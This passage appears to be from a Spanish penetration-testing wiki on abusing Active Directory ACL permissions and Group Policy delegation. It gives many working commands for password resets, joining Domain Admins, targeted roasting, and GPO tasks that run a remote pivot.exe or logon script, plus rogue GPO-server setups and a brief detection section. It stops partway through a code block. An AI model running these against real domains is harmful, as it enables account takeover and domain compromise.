# <span class="translation-source-anchor" id="abusing-active-directory-aclsaces"></span>Abuso de ACL/ACE de Active Directory

{{#include ../../../banners/hacktricks-training.md}}

**Esta página es principalmente un resumen de las técnicas de** [**https://www.ired.team/offensive-security-experiments/active-directory-kerberos-abuse/abusing-active-directory-acls-aces**](https://www.ired.team/offensive-security-experiments/active-directory-kerberos-abuse/abusing-active-directory-acls-aces) **y** [**https://www.ired.team/offensive-security-experiments/active-directory-kerberos-abuse/privileged-accounts-and-token-privileges**](https://www.ired.team/offensive-security-experiments/active-directory-kerberos-abuse/privileged-accounts-and-token-privileges)**. Para obtener más detalles, consulta los artículos originales.**<sup>[[1]](#references)[[2]](#references)[[3]](#references)</sup>

## BadSuccessor


{{#ref}}
BadSuccessor.md
{{#endref}}

Para el abuso de ACL de objetos eliminados y la reactivación de cuentas, consulta [Reactivación de la Papelera de reciclaje de AD](../privileged-groups-and-token-privileges.md#reanimating-a-deleted-account-through-delegated-acls).

## <span class="translation-source-anchor" id="genericall-rights-on-user"></span>**Permisos GenericAll sobre un usuario**

Este privilegio otorga a un atacante control total sobre una cuenta de usuario objetivo. Una vez confirmados los permisos `GenericAll` mediante el comando `Get-ObjectAcl`, un atacante puede:

- **Cambiar la contraseña del objetivo**: Con `net user <username> <password> /domain`, el atacante puede restablecer la contraseña del usuario.
- Desde Linux, puedes hacer lo mismo mediante SAMR con Samba `net rpc`:<sup>[[9]](#references)[[10]](#references)</sup>

```bash
# Reset target user's password over SAMR from Linux
net rpc password <samAccountName> '<NewPass>' -U <domain>/<user>%'<pass>' -S <dc_fqdn>
```

- **Si la cuenta está deshabilitada, eliminar el indicador UAC**: `GenericAll` permite editar `userAccountControl`. Desde Linux, BloodyAD puede quitar el indicador `ACCOUNTDISABLE`:<sup>[[8]](#references)[[10]](#references)</sup>

```bash
bloodyAD --host <dc_fqdn> -d <domain> -u <user> -p '<pass>' remove uac <samAccountName> -f ACCOUNTDISABLE
```

- **Kerberoasting dirigido**: Asigna un SPN a la cuenta del usuario para que sea vulnerable a Kerberoasting; luego usa Rubeus y targetedKerberoast.py para extraer e intentar descifrar los hashes del ticket-granting ticket (TGT).

```bash
Set-DomainObject -Credential $creds -Identity <username> -Set @{serviceprincipalname="fake/NOTHING"}
.\Rubeus.exe kerberoast /user:<username> /nowrap
Set-DomainObject -Credential $creds -Identity <username> -Clear serviceprincipalname -Verbose
```

- **ASREPRoasting dirigido**: Deshabilita la preautenticación del usuario, haciendo que su cuenta sea vulnerable a ASREPRoasting.

```bash
Set-DomainObject -Identity <username> -XOR @{UserAccountControl=4194304}
```

- **Credenciales sombra / vínculo de credencial de clave**: Con `GenericAll` sobre un usuario, puedes añadir una credencial basada en certificado y autenticarte como ese usuario sin cambiar su contraseña. Consulta:

{{#ref}}
shadow-credentials.md
{{#endref}}

## <span class="translation-source-anchor" id="genericall-rights-on-group"></span>**Permisos GenericAll sobre un grupo**

Este privilegio permite a un atacante manipular las pertenencias a grupos si tiene permisos `GenericAll` sobre un grupo como `Domain Admins`. Tras identificar el nombre distintivo del grupo con `Get-NetGroup`, el atacante puede:

- **Agregarse al grupo Domain Admins**: Esto puede hacerse mediante comandos directos o con módulos como Active Directory o PowerSploit.

```bash
net group "domain admins" spotless /add /domain
Add-ADGroupMember -Identity "domain admins" -Members spotless
Add-NetGroupUser -UserName spotless -GroupName "domain admins" -Domain "offense.local"
```

- Desde Linux también puedes usar BloodyAD para agregarte a grupos arbitrarios si tienes permisos GenericAll/Write sobre su pertenencia. Si el grupo objetivo está anidado en «Remote Management Users», obtendrás inmediatamente acceso WinRM a los hosts que admitan ese grupo:<sup>[[8]](#references)</sup>

```bash
# Linux tooling example (BloodyAD) to add yourself to a target group
bloodyAD --host <dc-fqdn> -d <domain> -u <user> -p '<pass>' add groupMember "<Target Group>" <user>

# If the target group is member of "Remote Management Users", WinRM becomes available
netexec winrm <dc-fqdn> -u <user> -p '<pass>'
```

## <span class="translation-source-anchor" id="genericall--genericwrite--write-on-computeruser"></span>**GenericAll / GenericWrite / Write sobre un equipo o usuario**

Tener estos privilegios sobre un objeto de equipo o una cuenta de usuario permite:

- **Delegación restringida basada en recursos de Kerberos**: Permite tomar el control de un objeto de equipo.
- **Credenciales sombra**: Usa esta técnica para suplantar una cuenta de equipo o usuario aprovechando los privilegios para crear credenciales sombra.

## <span class="translation-source-anchor" id="moving-an-object-into-inherited-ou-permissions"></span>Mover un objeto a una OU con permisos heredados

Una ruta puede combinar **permisos para mover una cuenta** con **permisos de escritura heredados de una OU de destino**, incluso cuando ninguno de los principales puede modificar inicialmente los atributos confidenciales de la cuenta. Verifica los permisos de movimiento del objeto de origen y `CreateChild` en el destino, mueve el objeto y vuelve a comprobar su DACL efectiva. Por ejemplo, el `Set-DomainObjectDN -Identity <user> -DestinationDN 'OU=<destination>,DC=<domain>,DC=<tld>'` de powerview.py mueve al usuario; después, un grupo controlado con `GenericWrite` heredado en esa OU puede añadir una [credencial sombra](shadow-credentials.md). El movimiento no crea por sí solo el derecho heredado.<sup>[[18]](#references)</sup>

Si tienes `GenericAll` en una OU, pero no hay una ACE heredada adecuada, `bloodyAD --host <dc> -d <domain> -k add genericAll 'OU=<destination>,DC=<domain>,DC=<tld>' <controlled-user>` puede añadir una para sus descendientes. Prueba la cuenta de destino por separado: **las cuentas protegidas por AdminSDHolder tienen la herencia deshabilitada**, por lo que una ACE de OU puede afectar a usuarios comunes, pero no a un usuario protegido. Consulta [AdminSDHolder y SDProp](../privileged-groups-and-token-privileges.md#adminsdholder-group).<sup>[[18]](#references)</sup>

Existe otra vía de abuso cuando un script privilegiado de limpieza programada selecciona OU según ACE controladas por un atacante y luego ejecuta `Set-ADObject -Clear adminCount` **y** `$acl.SetAccessRuleProtection($False, $False)` en sus descendientes. Si puedes modificar la DACL de la OU, concede al grupo que inspecciona el script la ACE `ExtendedRight` o `GenericAll` que necesita; verifica por separado que puedes invocar la tarea. La tarea privilegiada puede entonces restaurar la herencia en una cuenta previamente protegida, lo que permite que se aplique la ACE de la OU. Confirma el script exacto, el permiso para activar la tarea y la DACL resultante; borrar `adminCount` por sí solo no vuelve a habilitar la herencia, y SDProp puede volver a proteger las cuentas que sigan en grupos protegidos.<sup>[[18]](#references)</sup>

## <span class="translation-source-anchor" id="writeproperty-on-group"></span>**WriteProperty en un grupo**

Si un usuario tiene derechos `WriteProperty` sobre todos los objetos de un grupo específico (por ejemplo, `Domain Admins`), puede:

- **Añadirse al grupo Domain Admins**: esto puede lograrse combinando los comandos `net user` y `Add-NetGroupUser`, y permite escalar privilegios dentro del dominio.

```bash
net user spotless /domain; Add-NetGroupUser -UserName spotless -GroupName "domain admins" -Domain "offense.local"; net user spotless /domain
```

## <span class="translation-source-anchor" id="self-self-membership-on-group"></span>**Self (pertenencia propia) en un grupo**

Este privilegio permite a los atacantes añadirse a grupos específicos, como `Domain Admins`, mediante comandos que manipulan directamente la pertenencia a grupos. La siguiente secuencia de comandos permite añadirse al grupo:

```bash
net user spotless /domain; Add-NetGroupUser -UserName spotless -GroupName "domain admins" -Domain "offense.local"; net user spotless /domain
```

## <span class="translation-source-anchor" id="writeproperty-self-membership"></span>**WriteProperty (pertenencia propia)**

Este privilegio similar permite a los atacantes añadirse directamente a grupos modificando sus propiedades, si tienen el derecho `WriteProperty` sobre esos grupos. La confirmación y ejecución de este privilegio se realizan con:

```bash
Get-ObjectAcl -ResolveGUIDs | ? {$_.objectdn -eq "CN=Domain Admins,CN=Users,DC=offense,DC=local" -and $_.IdentityReference -eq "OFFENSE\spotless"}
net group "domain admins" spotless /add /domain
```

## <span class="translation-source-anchor" id="forcechangepassword"></span>**ForzarCambioContraseña**

Tener el `ExtendedRight` en una cuenta de usuario para `User-Force-Change-Password` permite restablecer contraseñas sin conocer la contraseña actual. Este derecho puede verificarse y aprovecharse mediante PowerShell u otras herramientas de línea de comandos, que ofrecen varios métodos para restablecer la contraseña de un usuario, incluidas sesiones interactivas y comandos de una sola línea para entornos no interactivos. Los comandos van desde simples invocaciones de PowerShell hasta el uso de `rpcclient` en Linux, lo que demuestra la versatilidad de los vectores de ataque.

```bash
Get-ObjectAcl -SamAccountName delegate -ResolveGUIDs | ? {$_.IdentityReference -eq "OFFENSE\spotless"}
Set-DomainUserPassword -Identity delegate -Verbose
Set-DomainUserPassword -Identity delegate -AccountPassword (ConvertTo-SecureString '123456' -AsPlainText -Force) -Verbose
```

```bash
rpcclient -U KnownUsername 10.10.10.192
> setuserinfo2 UsernameChange 23 'ComplexP4ssw0rd!'
```

## <span class="translation-source-anchor" id="writeowner-on-group"></span>**WriteOwner en un grupo**

Si un atacante descubre que tiene derechos `WriteOwner` sobre un grupo, puede cambiar la propiedad del grupo para que le pertenezca. Esto tiene especial impacto cuando el grupo en cuestión es `Domain Admins`, ya que cambiar la propiedad permite un mayor control sobre los atributos y la pertenencia al grupo. El proceso consiste en identificar el objeto correcto mediante `Get-ObjectAcl` y luego usar `Set-DomainObjectOwner` para modificar el propietario, ya sea por SID o por nombre.

```bash
Get-ObjectAcl -ResolveGUIDs | ? {$_.objectdn -eq "CN=Domain Admins,CN=Users,DC=offense,DC=local" -and $_.IdentityReference -eq "OFFENSE\spotless"}
Set-DomainObjectOwner -Identity S-1-5-21-2552734371-813931464-1050690807-512 -OwnerIdentity "spotless" -Verbose
Set-DomainObjectOwner -Identity Herman -OwnerIdentity nico
```

## <span class="translation-source-anchor" id="genericwrite-on-user"></span>**GenericWrite en un usuario**

Este permiso permite a un atacante modificar las propiedades de un usuario. En concreto, con acceso `GenericWrite`, el atacante puede cambiar la ruta del script de inicio de sesión de un usuario para ejecutar un script malicioso cuando este inicie sesión. Esto se logra usando el comando `Set-ADObject` para actualizar la propiedad `scriptpath` del usuario objetivo y hacer que apunte al script del atacante.

```bash
Set-ADObject -SamAccountName delegate -PropertyName scriptpath -PropertyValue "\\10.0.0.5\totallyLegitScript.ps1"
```

Puede bastar con una ACE `WriteProperty` más limitada, cuyo alcance se restrinja al atributo [`scriptPath` del usuario](https://learn.microsoft.com/en-us/openspecs/windows_protocols/ms-ada3/c640630e-23ff-44e7-886f-16df9574039e); no se requiere `GenericWrite`. Combina ese permiso sobre el atributo con un script modificable en el árbol `SYSVOL\<domain>\scripts` o `NETLOGON` del dominio y evalúa si es probable que el usuario objetivo inicie sesión y acceda al script. El script se ejecuta en el contexto de ese usuario al iniciar sesión. Revisa por separado las ACL efectivas de AD y de los archivos/recursos compartidos; una ACE Allow coincidente o un directorio modificable, por sí solos, no demuestran que la ruta completa sea viable.

## <span class="translation-source-anchor" id="genericwrite-on-group"></span>**GenericWrite en un grupo**

Con este privilegio, los atacantes pueden manipular la pertenencia a grupos, por ejemplo, agregándose a sí mismos u otros usuarios a grupos específicos. El proceso consiste en crear un objeto de credenciales, usarlo para agregar o quitar usuarios de un grupo y verificar los cambios de pertenencia con comandos de PowerShell.

```bash
$pwd = ConvertTo-SecureString 'JustAWeirdPwd!$' -AsPlainText -Force
$creds = New-Object System.Management.Automation.PSCredential('DOMAIN\username', $pwd)
Add-DomainGroupMember -Credential $creds -Identity 'Group Name' -Members 'username' -Verbose
Get-DomainGroupMember -Identity "Group Name" | Select MemberName
Remove-DomainGroupMember -Credential $creds -Identity "Group Name" -Members 'username' -Verbose
```

- Desde Linux, `net` de Samba puede agregar o quitar miembros si tienes `GenericWrite` sobre el grupo (útil cuando PowerShell/RSAT no están disponibles):<sup>[[9]](#references)[[10]](#references)</sup>

```bash
# Add yourself to the target group via SAMR
net rpc group addmem "<Group Name>" <user> -U <domain>/<user>%'<pass>' -S <dc_fqdn>
# Verify current members
net rpc group members "<Group Name>" -U <domain>/<user>%'<pass>' -S <dc_fqdn>
```

## **WriteDACL + WriteOwner**

Ser propietario de un objeto de AD y tener privilegios `WriteDACL` sobre él permite que un atacante se otorgue privilegios `GenericAll` sobre el objeto. Esto se logra manipulando ADSI, lo que permite controlar por completo el objeto y modificar sus pertenencias a grupos. Aun así, existen limitaciones al intentar explotar estos privilegios mediante los cmdlets `Set-Acl` / `Get-Acl` del módulo de Active Directory.<sup>[[4]](#references)[[7]](#references)</sup>

```bash
$ADSI = [ADSI]"LDAP://CN=test,CN=Users,DC=offense,DC=local"
$IdentityReference = (New-Object System.Security.Principal.NTAccount("spotless")).Translate([System.Security.Principal.SecurityIdentifier])
$ACE = New-Object System.DirectoryServices.ActiveDirectoryAccessRule $IdentityReference,"GenericAll","Allow"
$ADSI.psbase.ObjectSecurity.SetAccessRule($ACE)
$ADSI.psbase.commitchanges()
```

### <span class="translation-source-anchor" id="writedaclwriteowner-quick-takeover-powerview"></span>Toma de control rápida con WriteDACL/WriteOwner (PowerView)

Si tienes `WriteOwner` y `WriteDacl` sobre un usuario o una cuenta de servicio, puedes tomar el control total y restablecer su contraseña con PowerView sin conocer la contraseña anterior:

```powershell
# Load PowerView
. .\PowerView.ps1

# Grant yourself full control over the target object (adds GenericAll in the DACL)
Add-DomainObjectAcl -Rights All -TargetIdentity <TargetUserOrDN> -PrincipalIdentity <YouOrYourGroup> -Verbose

# Set a new password for the target principal
$cred = ConvertTo-SecureString 'P@ssw0rd!2025#' -AsPlainText -Force
Set-DomainUserPassword -Identity <TargetUser> -AccountPassword $cred -Verbose
```

Notes:
- Es posible que primero debas cambiar el propietario a tu nombre si solo tienes `WriteOwner`:

```powershell
Set-DomainObjectOwner -Identity <TargetUser> -OwnerIdentity <You>
```

- Valida el acceso mediante cualquier protocolo (SMB/LDAP/RDP/WinRM) después de restablecer la contraseña.

## <span class="translation-source-anchor" id="replication-on-the-domain-dcsync"></span>**Replicación en el dominio (DCSync)**

El ataque DCSync aprovecha permisos específicos de replicación en el dominio para hacerse pasar por un controlador de dominio y sincronizar datos, incluidas las credenciales de usuario. Esta potente técnica requiere permisos como `DS-Replication-Get-Changes`, lo que permite a los atacantes extraer información confidencial del entorno de AD sin acceso directo a un controlador de dominio.<sup>[[5]](#references)</sup> [**Más información sobre el ataque DCSync aquí.**](../dcsync.md)

## Delegación de GPO <a href="#gpo-delegation" id="gpo-delegation"></a>

### <span class="translation-source-anchor" id="gpo-delegation-1"></span>Delegación de GPO

El acceso delegado para administrar objetos de directiva de grupo (GPO) puede presentar riesgos de seguridad importantes. Por ejemplo, si a un usuario como `offense\spotless` se le delegan derechos de administración de GPO, puede tener privilegios como **WriteProperty**, **WriteDacl** y **WriteOwner**. Estos permisos pueden aprovecharse con fines maliciosos, como se identificó mediante PowerView: `bash Get-ObjectAcl -ResolveGUIDs | ? {$_.IdentityReference -eq "OFFENSE\spotless"}`<sup>[[6]](#references)</sup>

### <span class="translation-source-anchor" id="enumerate-gpo-permissions"></span>Enumerar permisos de GPO

Para identificar GPO mal configuradas, se pueden encadenar los cmdlets de PowerSploit. Esto permite descubrir las GPO que un usuario específico tiene permiso para administrar: `powershell Get-NetGPO | %{Get-ObjectAcl -ResolveGUIDs -Name $_.Name} | ? {$_.IdentityReference -eq "OFFENSE\spotless"}`

**Equipos a los que se aplica una directiva determinada**: Es posible determinar a qué equipos se aplica una GPO específica, lo que ayuda a comprender el alcance del posible impacto. `powershell Get-NetOU -GUID "{DDC640FF-634A-4442-BC2E-C05EED132F0C}" | % {Get-NetComputer -ADSpath $_}`

**Directivas aplicadas a un equipo determinado**: Para ver qué directivas se aplican a un equipo en particular, se pueden utilizar comandos como `Get-DomainGPO`.

**OU a las que se aplica una directiva determinada**: Se pueden identificar las unidades organizativas (OU) afectadas por una directiva determinada mediante `Get-DomainOU`.

También puedes usar la herramienta [**GPOHound**](https://github.com/cogiceo/GPOHound) para enumerar las GPO y encontrar problemas en ellas.

### <span class="translation-source-anchor" id="abuse-gpo---new-gpoimmediatetask"></span>Abusar de GPO - New-GPOImmediateTask

Las GPO mal configuradas pueden explotarse para ejecutar código, por ejemplo, mediante la creación de una tarea programada inmediata. Esto se puede hacer para agregar un usuario al grupo de administradores locales en los equipos afectados, elevando considerablemente los privilegios:

```bash
New-GPOImmediateTask -TaskName evilTask -Command cmd -CommandArguments "/c net localgroup administrators spotless /add" -GPODisplayName "Misconfigured Policy" -Verbose -Force
```

### <span class="translation-source-anchor" id="grouppolicy-module---abuse-gpo"></span>Módulo GroupPolicy - Abusar de GPO

El módulo GroupPolicy, si está instalado, permite crear y vincular nuevas GPO, así como establecer preferencias, como valores del registro, para ejecutar puertas traseras en los equipos afectados. Este método requiere que se actualice la GPO y que un usuario inicie sesión en el equipo para ejecutar la acción:

```bash
New-GPO -Name "Evil GPO" | New-GPLink -Target "OU=Workstations,DC=dev,DC=domain,DC=io"
Set-GPPrefRegistryValue -Name "Evil GPO" -Context Computer -Action Create -Key "HKLM\Software\Microsoft\Windows\CurrentVersion\Run" -ValueName "Updater" -Value "%COMSPEC% /b /c start /b /min \\dc-2\software\pivot.exe" -Type ExpandString
```

### <span class="translation-source-anchor" id="sharpgpoabuse---abuse-gpo"></span>SharpGPOAbuse - Abusar de GPO

SharpGPOAbuse ofrece una forma de abusar de las GPO existentes mediante la adición de tareas o la modificación de la configuración, sin necesidad de crear GPO nuevas. Esta herramienta requiere modificar las GPO existentes o usar herramientas RSAT para crear otras nuevas antes de aplicar los cambios:

```bash
.\SharpGPOAbuse.exe --AddComputerTask --TaskName "Install Updates" --Author NT AUTHORITY\SYSTEM --Command "cmd.exe" --Arguments "/c \\dc-2\software\pivot.exe" --GPOName "PowerShell Logging"
```

### <span class="translation-source-anchor" id="force-policy-update"></span>Forzar la actualización de directivas

Las GPO suelen actualizarse aproximadamente cada 90 minutos. Para acelerar este proceso, especialmente después de implementar un cambio, se puede usar el comando `gpupdate /force` en el equipo objetivo para forzar una actualización inmediata de las directivas. Este comando garantiza que cualquier modificación de las GPO se aplique sin tener que esperar al siguiente ciclo de actualización automática.

### <span class="translation-source-anchor" id="under-the-hood"></span>En detalle

Al inspeccionar las tareas programadas de una GPO determinada, como `Misconfigured Policy`, se puede confirmar la incorporación de tareas como `evilTask`. Estas tareas se crean mediante scripts o herramientas de línea de comandos cuyo objetivo es modificar el comportamiento del sistema o escalar privilegios.

La estructura de la tarea, tal como se muestra en el archivo de configuración XML generado por `New-GPOImmediateTask`, describe los detalles de la tarea programada, incluido el comando que se ejecutará y sus desencadenadores. Este archivo representa cómo se definen y administran las tareas programadas dentro de las GPO y proporciona un método para ejecutar comandos o scripts arbitrarios como parte de la aplicación de directivas.

### <span class="translation-source-anchor" id="users-and-groups"></span>Usuarios y grupos

Las GPO también permiten manipular las pertenencias de usuarios y grupos en los sistemas de destino. Al editar directamente los archivos de directiva de Usuarios y grupos, los atacantes pueden agregar usuarios a grupos con privilegios, como el grupo local `administrators`. Esto es posible mediante la delegación de permisos de administración de GPO, que permite modificar los archivos de directiva para incluir nuevos usuarios o cambiar las pertenencias a grupos.

El archivo de configuración XML de Usuarios y grupos describe cómo se implementan estos cambios. Al agregar entradas a este archivo, se pueden conceder privilegios elevados a usuarios específicos en los sistemas afectados. Este método ofrece una vía directa para la escalada de privilegios mediante la manipulación de GPO.

Para la configuración de seguridad, como la pertenencia a grupos locales y los derechos de usuario, inspeccione también la plantilla de GPO aplicada en `Machine\Microsoft\Windows NT\SecEdit\GptTmpl.inf` y la ACL del directorio `SecEdit`. Un directorio o archivo con permisos de escritura es una pista para la revisión: el acceso efectivo al recurso compartido SYSVOL, las ACL de denegación y heredadas, los permisos del contenedor de directivas de grupo, el ámbito de la directiva y la actualización del cliente siguen determinando si un cambio puede surtir efecto. La pertenencia a un grupo llamado «GPO Managers» por sí sola no otorga derechos de edición. [Microsoft documenta esta ruta de plantilla y la separación entre el contenedor y la plantilla de directivas de grupo.](https://learn.microsoft.com/en-us/openspecs/windows_protocols/ms-gpsb/a600273b-75fc-4ce7-a1a3-ae221e102e91)

Además, también pueden considerarse otros métodos para ejecutar código o mantener la persistencia, como aprovechar scripts de inicio o cierre de sesión, modificar claves del registro para la ejecución automática, instalar software mediante archivos .msi o editar configuraciones de servicios. Estas técnicas ofrecen diversas vías para mantener el acceso y controlar los sistemas de destino mediante el abuso de las GPO.

### <span class="translation-source-anchor" id="redirecting-gpcgpt-retrieval-to-authenticated-rogue-services"></span>Redirección de la recuperación de GPC/GPT a servicios fraudulentos autenticados

Una GPO consta de un **contenedor de directivas de grupo (GPC)** LDAP con metadatos y una **plantilla de directivas de grupo (GPT)** alojada en SMB que contiene los archivos de directiva. Durante la actualización, el cliente sigue el `gPLink` del contenedor, lee el GPC al que hace referencia y su `gPCFileSysPath` y, a continuación, descarga la GPT desde esa ruta UNC. En consecuencia, el acceso de escritura al propio GPC o al `gPLink` de una OU, un sitio o un dominio puede convertirse en procesamiento de directivas con privilegios.<sup>[[12]](#references)[[13]](#references)[[14]](#references)[[15]](#references)</sup>

#### <span class="translation-source-anchor" id="gpcfilesyspath-poisoning-with-gpoddity"></span>Envenenamiento de `gPCFileSysPath` con GPOddity

Si la entidad controlada puede escribir en el GPC de destino (directamente o mediante **retransmisión NTLM a LDAP**), sustituya `gPCFileSysPath` por una ruta UNC alojada por el atacante. [GPOddity](https://github.com/synacktiv/GPOddity) automatiza el cambio LDAP y sirve una GPT maliciosa que contiene archivos de directiva basados en módulos o una tarea inmediata que el cliente de directivas de grupo ejecuta como `NT AUTHORITY\SYSTEM`.<sup>[[12]](#references)[[15]](#references)[[16]](#references)</sup>

Un recurso compartido SMB anónimo o que no requiera credenciales no basta en los clientes Windows actuales: SMB Secure Negotiate exige demostrar que la autenticación se completó correctamente, por lo que el servicio fraudulento debe validar la identidad del dominio, derivar la clave de sesión SMB y firmar correctamente sus respuestas. En el modo integrado, configure GPOddity con una cuenta de equipo controlada y su clave de servicio; luego, seleccione una carga útil del lado del equipo o del usuario en la sección `[COMMANDS]`.<sup>[[15]](#references)[[16]](#references)</sup>

```ini
[SMB]
smb-mode=embedded
smb-machine=SCAPY$
smb-ip=<attacker_ip>
smb-nt=<machine_nt_hash>
smb-share=gpoddity
smb-iface=eth0
```

```bash
python3 gpoddity.py --config config.ini -v
```

**Caso límite de GPO de usuario:** después de MS16-072, Windows sigue creando dos sesiones SMB2 en la **misma conexión TCP**: la sesión de usuario lee `GPT.INI` y, a continuación, la sesión de la cuenta de equipo lee la configuración efectiva, como `ScheduledTasks.xml`. Por tanto, un servidor fraudulento debe indexar el estado de autenticación, las claves de sesión y las claves de firma por `SessionId` de SMB2, no solo por socket. La bifurcación de Scapy integrada en GPOddity/OUned implementa esto mediante `SMBStreamSocketMultiplexing` y un `SMBServer` compatible con la multiplexación; de lo contrario, los servidores Impacket/Scapy de una sola sesión reutilizan el estado de firma incorrecto y fallan con las directivas de usuario.<sup>[[15]](#references)</sup>

#### <span class="translation-source-anchor" id="gplink-poisoning-with-ouned"></span>Envenenamiento de `gPLink` con OUned

Con `WriteGPLink`, `GenericWrite` o un control equivalente sobre una OU, un sitio o un dominio, un atacante puede añadir un vínculo cuyo DN de GPC se sirve desde un host LDAP controlado por el atacante. Este método se presentó originalmente por Petros Koutroumpis; [OUned](https://github.com/synacktiv/OUned) automatiza la escritura LDAP y la cadena maliciosa GPC/GPT.<sup>[[13]](#references)[[14]](#references)[[17]](#references)</sup>

```text
[LDAP://cn={7B7D6B23-26F8-4E4B-AF23-F9B9005167F6},cn=policies,cn=system,DC=attacker,DC=corp,DC=com;0]
```

La víctima primero se autentica en el servicio LDAP malicioso y recibe un GPC cuyo `gPCFileSysPath` apunta al servicio SMB malicioso; después se autentica en SMB y aplica el GPT suministrado. Por lo tanto, OUned necesita una cuenta con un SPN LDAP, una cuenta de máquina con un SPN HOST para SMB (la misma cuenta de máquina puede cumplir ambos requisitos) y resolución DNS o reenvío inverso que dirija los puertos 389 y 445 al host del operador.<sup>[[15]](#references)[[17]](#references)</sup>

```bash
python3 OUned.py --config config.ini -v
```

El servidor LDAP Scapy integrado en OUned valida Kerberos/SPNEGO con la clave real del servicio controlado y proporciona datos GPC arbitrarios desde JSON. La clave JSON vacía representa rootDSE, los prefijos `base64:` representan valores binarios y el servidor admite operaciones de adición, eliminación, modificación y búsqueda, además de búsquedas `BASE`, `LEVEL` y `SUBTREE`; puede negociar sin protección, con integridad o con confidencialidad. Esto permite reutilizar el servicio cuando otro componente de Windows sigue una referencia LDAP controlada por un atacante, pero exige que LDAP esté autenticado.<sup>[[15]](#references)</sup>

No des por hecho que sincronizar la contraseña de una cuenta en un dominio ficticio reproduce todas las claves Kerberos: RC4 se deriva de la contraseña, mientras que la función de derivación de claves AES también usa una sal derivada del nombre de host/dominio del principal. Proporcionar la clave AES real de la cuenta a `KerberosSSP` evita forzar RC4 mediante un cambio detectable en `msDS-SupportedEncryptionTypes`, atributo de la cuenta de máquina que esta puede modificar por sí misma.<sup>[[15]](#references)</sup>

#### <span class="translation-source-anchor" id="detection-pivots"></span>Puntos de detección

Correlaciona los cambios en `gPCFileSysPath` o `gPLink` con los cambios de versión de GPO y los nuevos archivos XML de tareas inmediatas o programadas. Investiga los vínculos a contextos de nomenclatura inesperados, los hosts UNC ajenos al conjunto aprobado de DC/SYSVOL, los registros DNS que redirigen nombres de cuentas de máquina y los tickets de servicio LDAP/CIFS para cuentas de máquina inusuales, y los cambios en `msDS-SupportedEncryptionTypes` que habilitan RC4.<sup>[[15]](#references)</sup>

### <span class="translation-source-anchor" id="cross-domain-site-gpo-linking-from-a-child-dc"></span>Vinculación de GPO de sitio entre dominios desde un DC secundario

Los objetos de sitio de AD se encuentran en el contexto de nomenclatura Configuration de todo el bosque, no en una OU de dominio. Si controlas **SYSTEM en un DC escribible del dominio secundario**, puedes modificar el `gPLink` de un sitio mediante la réplica local de Configuration de ese DC. Entonces, un GPO alojado en el dominio secundario puede llegar a los equipos de otros dominios que pertenezcan al sitio, incluido un DC del dominio raíz. Esto no depende de inyectar SID a través de la relación de confianza. Es distinto de tener una ACE `WriteGPLink` delegada en el sitio: el token de administrador del dominio secundario por sí solo no constituye el contexto de seguridad requerido.<sup>[[19]](#references)[[20]](#references)</sup>

Identifica el sitio del DC de destino con `Get-ADDomainController -Filter * -Server root.example | Select-Object HostName,Site`.<sup>[[23]](#references)</sup> Prepara un GPO del dominio secundario con una acción del **lado del equipo** , como la tarea inmediata descrita [arriba](#abuse-gpo---new-gpoimmediatetask). GroupPolicyBackdoor puede insertar una tarea con un filtro por nombre de equipo, lo que limita qué hosts del sitio la ejecutan.<sup>[[20]](#references)[[22]](#references)</sup> Confirma que el equipo de destino tenga los permisos **Leer** y **Aplicar directiva de grupo** en el GPO del dominio secundario y que pueda acceder a su GPC/GPT mediante LDAP y SMB.<sup>[[20]](#references)[[24]](#references)</sup>

Desde un shell que se ejecute como SYSTEM **en el DC secundario**, dirige `New-GPLink` al mismo DC con `-Server`. Sin esta opción, el cmdlet podría ponerse en contacto con otro DC, donde el SID de SYSTEM local del DC secundario no otorga autoridad para modificar el sitio. Especifica `-Domain` para que el cmdlet resuelva el GPO en el dominio secundario.<sup>[[19]](#references)[[21]](#references)</sup>

```powershell
$siteDN = 'CN=Default-First-Site-Name,CN=Sites,CN=Configuration,DC=root,DC=example'
New-GPLink -Name 'Controlled-Child-GPO' -Target $siteDN -Domain child.root.example -Server child-dc.child.root.example
Get-ADObject -Identity $siteDN -Server child-dc.child.root.example -Properties gPLink | Select-Object -ExpandProperty gPLink
```

Espera a que se replique la partición Configuration y se actualice la directiva; luego verifica la **directiva resultante en el DC de destino**, no solo el valor de `gPLink`. La ruta falla si el objetivo no puede acceder a la GPO del dominio secundario o queda excluido por un filtro. Para conocer el contexto de los límites de confianza, consulta [la escalada de privilegios en el bosque](../#exploit-writeable-configuration-nc).<sup>[[19]](#references)[[20]](#references)</sup>

### <span class="translation-source-anchor" id="writegplink--unc-path-hijacking-arp-spoofing"></span>WriteGPLink + secuestro de ruta UNC (suplantación de ARP)

`WriteGPLink` sobre una OU o un dominio permite modificar el atributo `gPLink` del contenedor objetivo y **forzar la aplicación de una GPO existente** sin editar la propia GPO. Esto resulta interesante cuando la GPO vinculada ya hace referencia a contenido remoto mediante **rutas UNC** (`\\HOST\share\...`), ya que los usuarios autenticados pueden leer **SYSVOL** y buscar políticas reutilizables sin conexión.<sup>[[11]](#references)</sup>

Flujo de trabajo general:

1. Usa BloodHound para identificar una entidad de seguridad con `WriteGPLink` sobre una OU y enumerar los equipos y usuarios de esa OU.
2. Clona `SYSVOL` en modo de solo lectura y analiza las GPO en busca de **instalación de software**, **asignaciones de unidades** (`Drives.xml`) y **scripts de inicio de sesión/inicio** que hagan referencia a rutas UNC.
3. Prefiere las políticas que apunten a un **nombre de host directo** (por ejemplo, `\\DC02\share\pkg.msi`) en lugar de rutas de espacios de nombres DFS/dominio, porque las rutas basadas en nombres de host son más fáciles de redirigir mediante suplantación de nivel 2.
4. Añade el GUID de la GPO elegida a `gPLink` de la OU objetivo para que la víctima procese esa política ya existente.
5. En el mismo dominio de difusión, suplanta por ARP el host UNC y asigna su IP localmente (`ip addr add <target_ip>/32 dev <iface>`) para que el tráfico SMB de la víctima llegue a tu host.
6. Sirve la ruta/nombre de archivo esperados desde un servidor SMB controlado por el atacante (por ejemplo, `smbserver.py`) y espera a que se procese la política normalmente.

Ejemplo de recopilación de `SYSVOL` y correlación de GPO:

```bash
mkdir -p /mnt/$DOMAIN/SYSVOL/
mount -t cifs -o username=$USER,password=$PASS,domain=$DOMAIN,ro "//$DC_IP/SYSVOL" "/mnt/$DOMAIN/SYSVOL/"
rsync -av --exclude="PolicyDefinitions" --update /mnt/$DOMAIN/SYSVOL .
python3 parse_sysvol.py software -s <SYSVOL> -b <BloodHound_Folder>
python3 parse_sysvol.py drives -s <SYSVOL> -b <BloodHound_Folder>
python3 parse_sysvol.py scripts -s <SYSVOL> -b <BloodHound_Folder>
```

Vincula la GPO existente a la OU objetivo:

```bash
